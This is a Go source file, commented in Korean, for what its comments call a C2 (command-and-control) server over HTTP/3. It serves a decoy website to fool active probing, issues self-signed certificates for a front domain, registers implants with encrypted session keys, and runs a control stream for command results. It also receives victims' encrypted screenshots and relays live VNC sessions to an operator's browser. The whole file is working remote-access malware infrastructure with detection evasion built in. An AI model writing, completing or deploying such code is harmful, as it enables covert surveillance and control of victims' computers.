package main

import (
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"io"
	"io/fs"
	"math/big"
	"net"
	"net/http"
	"path"
	"strings"
	"time"

	"github.com/quic-go/quic-go"
	"github.com/quic-go/quic-go/http3"

	"rhkwp/protocol"
)

// serveDecoy: 능동 프로브 대응용 정적 사이트 (스펙 §8.2)
func serveDecoy(mux *http.ServeMux) {
	sub, err := fs.Sub(webFS, "web/decoy")
	if err != nil {
		panic(err)
	}
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/v1/") { // C2 경로는 h3Handler가 별도 등록
			serveDecoy404(w)
			return
		}
		serveDecoyFile(w, r, sub)
	})
	mux.HandleFunc("/v1/config", func(w http.ResponseWriter, r *http.Request) { // 정크 트레인용 스텁 (스펙 §5)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"flags":{"replay":true,"sample":0.1}}`))
	})
}

// serveDecoyFile: decoy 자산을 서빙하고, 미지 경로는 404.html로 응답 (스펙 §8.2)
// 경로는 path.Clean으로 정규화해 sub-FS 밖 탈출을 막는다.
func serveDecoyFile(w http.ResponseWriter, r *http.Request, sub fs.FS) {
	name := strings.TrimPrefix(path.Clean("/"+r.URL.Path), "/")
	if name == "" {
		name = "index.html"
	}
	if _, err := fs.Stat(sub, name); err != nil {
		serveDecoy404(w)
		return
	}
	http.FileServer(http.FS(sub)).ServeHTTP(w, r)
}

// serveDecoy404: decoy 404 페이지를 상태 404로 응답 (능동 프로브가 사이트 구조를 추측하지 못하게)
func serveDecoy404(w http.ResponseWriter) {
	b, err := webFS.ReadFile("web/decoy/404.html")
	if err != nil {
		http.Error(w, "404 page not found", http.StatusNotFound)
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.WriteHeader(http.StatusNotFound)
	_, _ = w.Write(b)
}

// selfSignedCert: 프런트 도메인 SAN을 가진 자체 서명 ECDSA P-256 인증서 (스펙 §8.1, D2)
func selfSignedCert(front string) (tls.Certificate, error) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return tls.Certificate{}, err
	}
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(1),
		Subject:      pkix.Name{CommonName: front},
		DNSNames:     []string{front},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(90 * 24 * time.Hour),
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return tls.Certificate{}, err
	}
	return tls.Certificate{Certificate: [][]byte{der}, PrivateKey: key}, nil
}

// newH3Server: 인증서·셰이핑 설정을 반영한 HTTP/3 서버 (스펙 §8.1)
func newH3Server(h http.Handler, cert tls.Certificate, mask protocol.Mask) *http3.Server {
	return &http3.Server{
		TLSConfig:  &tls.Config{Certificates: []tls.Certificate{cert}, NextProtos: []string{"h3"}},
		QUICConfig: &quic.Config{MaxIdleTimeout: mask.Idle, KeepAlivePeriod: mask.KeepAlive},
		Handler:    h,
	}
}

// h3Handler: decoy 사이트 + C2 엔드포인트 (스펙 §8.3~§8.4).
func (s *server) h3Handler() http.Handler {
	mux := http.NewServeMux()
	serveDecoy(mux)
	mux.HandleFunc("/v1/register", s.handleRegister)
	mux.HandleFunc("/v1/stream", s.handleStream)
	mux.HandleFunc("/v1/snapshot", s.handleSnapshot)
	mux.HandleFunc("/v1/live", s.handleLive)
	return mux
}

// bearer: Authorization 헤더에서 Bearer 토큰을 추출한다. 없거나 형식이 다르면 "".
func bearer(r *http.Request) string {
	const prefix = "Bearer "
	a := r.Header.Get("Authorization")
	if len(a) > len(prefix) && strings.EqualFold(a[:len(prefix)], prefix) {
		return a[len(prefix):]
	}
	return ""
}

// handleRegister: base 키로 reg를 복호해 세션을 생성/재사용하고 skey(세션키·토큰)를 반환한다 (스펙 §8.4).
func (s *server) handleRegister(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusBadRequest)
		return
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, protocol.MaxFrameBytes))
	if err != nil {
		http.Error(w, "read body", http.StatusBadRequest)
		return
	}
	raw, err := s.base.Open(body)
	if err != nil {
		http.Error(w, "bad body", http.StatusBadRequest)
		return
	}
	var m protocol.Msg
	if err := m.Decode(raw); err != nil || m.T != protocol.TReg {
		http.Error(w, "bad reg", http.StatusBadRequest)
		return
	}
	_, sid, key, tok, err := s.addSess(m.Host, r.RemoteAddr)
	if err != nil {
		http.Error(w, "session", http.StatusInternalServerError)
		return
	}
	s.pushMachines()
	// sid·key·tok은 addSess가 s.mu 아래에서 발급해 반환한 값 그대로 쓴다.
	// 여기서 *sess를 다시 읽으면 동시 재등록이 교체한 다른 클라이언트의 자격이 섞일 수 있다.
	sk := &protocol.Msg{T: protocol.TSKey, SID: sidHex(sid), K: base64.StdEncoding.EncodeToString(key), Tok: tok}
	plain, err := sk.Encode()
	if err != nil {
		http.Error(w, "encode", http.StatusInternalServerError)
		return
	}
	ct, err := s.base.Seal(plain)
	if err != nil {
		http.Error(w, "seal", http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write(ct)
}

// handleStream: 제어 스트림. 하이재킹 후 프레임 루프 (스펙 §8.3).
func (s *server) handleStream(w http.ResponseWriter, r *http.Request) {
	ss := s.byToken(bearer(r))
	if ss == nil {
		w.WriteHeader(http.StatusUnauthorized)
		return
	}
	hs, ok := w.(http3.HTTPStreamer)
	if !ok {
		w.WriteHeader(http.StatusInternalServerError)
		return
	}
	st := hs.HTTPStream() // 응답 헤더 200 전송 + 스트림 소유권 획득
	// 세션키는 재등록 시 교체되므로 스트림 수명 동안 고정해 캡처한다 (s.mu 아래 1회 읽기).
	// pad도 같은 뮤텍스 아래 캡처해, 테스트가 s.mask를 교체해도 -race에서 안전하게 새 값을 쓴다.
	s.mu.Lock()
	ciph := ss.cipher
	pad := s.mask.Pad
	s.mu.Unlock()
	wr := &h3Writer{w: st, ciph: ciph, pad: pad, alive: true}
	s.attachCtl(ss, wr)
	defer s.detachCtl(ss, wr)
	defer st.Close()
	for {
		m, err := protocol.ReadMsg(st, ciph)
		if err != nil {
			return
		}
		s.touch(ss)
		switch m.T {
		case protocol.TRes:
			s.broadcast(m)
		case protocol.TEvt:
			s.pushEvt(m)
		case protocol.TBeat:
			_ = wr.send(&protocol.Msg{T: protocol.TBeat, SID: m.SID})
		}
	}
}

// handleSnapshot: 인증된 스냅샷(JPEG)을 복호해 모든 ws 노드에 frame으로 브로드캐스트한다 (스펙 §8.4).
func (s *server) handleSnapshot(w http.ResponseWriter, r *http.Request) {
	ss := s.byToken(bearer(r))
	if ss == nil {
		w.WriteHeader(http.StatusUnauthorized)
		return
	}
	// 세션키·sid를 s.mu 아래에서 1회 캡처 (재등록 경합 방지).
	s.mu.Lock()
	ciph, sid := ss.cipher, ss.sid
	s.mu.Unlock()
	body, err := io.ReadAll(io.LimitReader(r.Body, protocol.MaxFrameBytes))
	if err != nil {
		http.Error(w, "read body", http.StatusBadRequest)
		return
	}
	jpg, err := ciph.Open(body)
	if err != nil {
		http.Error(w, "bad body", http.StatusBadRequest)
		return
	}
	s.touch(ss)
	for _, w := range s.wsl() {
		w.send(&wsOut{T: "frame", SID: sidHex(sid), J: base64.StdEncoding.EncodeToString(jpg)})
	}
	w.WriteHeader(http.StatusNoContent)
}

// handleLive: kind=1(VNC) 스트림을 대기 중인 브라우저에 넘긴다 (스펙 §8.4).
func (s *server) handleLive(w http.ResponseWriter, r *http.Request) {
	ss := s.byToken(bearer(r))
	if ss == nil {
		w.WriteHeader(http.StatusUnauthorized)
		return
	}
	hs, ok := w.(http3.HTTPStreamer)
	if !ok {
		w.WriteHeader(http.StatusInternalServerError)
		return
	}
	st := hs.HTTPStream()
	s.touch(ss)
	if !s.attachVNC(ss.sid, st) {
		_ = st.Close() // 대기자가 없으면 스트림 종료
		return
	}
	// 성공 시 bridge(vnc.go)가 양쪽을 소유하므로 여기서 닫지 않는다.
}

// frontDefault: 첫 비루프백 IPv4를 프런트 도메인으로 유도 (스펙 §8.1, D3).
// 네트워크 I/O 없음, 실패 시 빈 문자열.
func frontDefault() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return ""
	}
	for _, a := range addrs {
		ipn, ok := a.(*net.IPNet)
		if !ok {
			continue
		}
		ip := ipn.IP
		if ip == nil || ip.To4() == nil || ip.IsLoopback() {
			continue
		}
		return protocol.FrontForIP(ip)
	}
	return ""
}
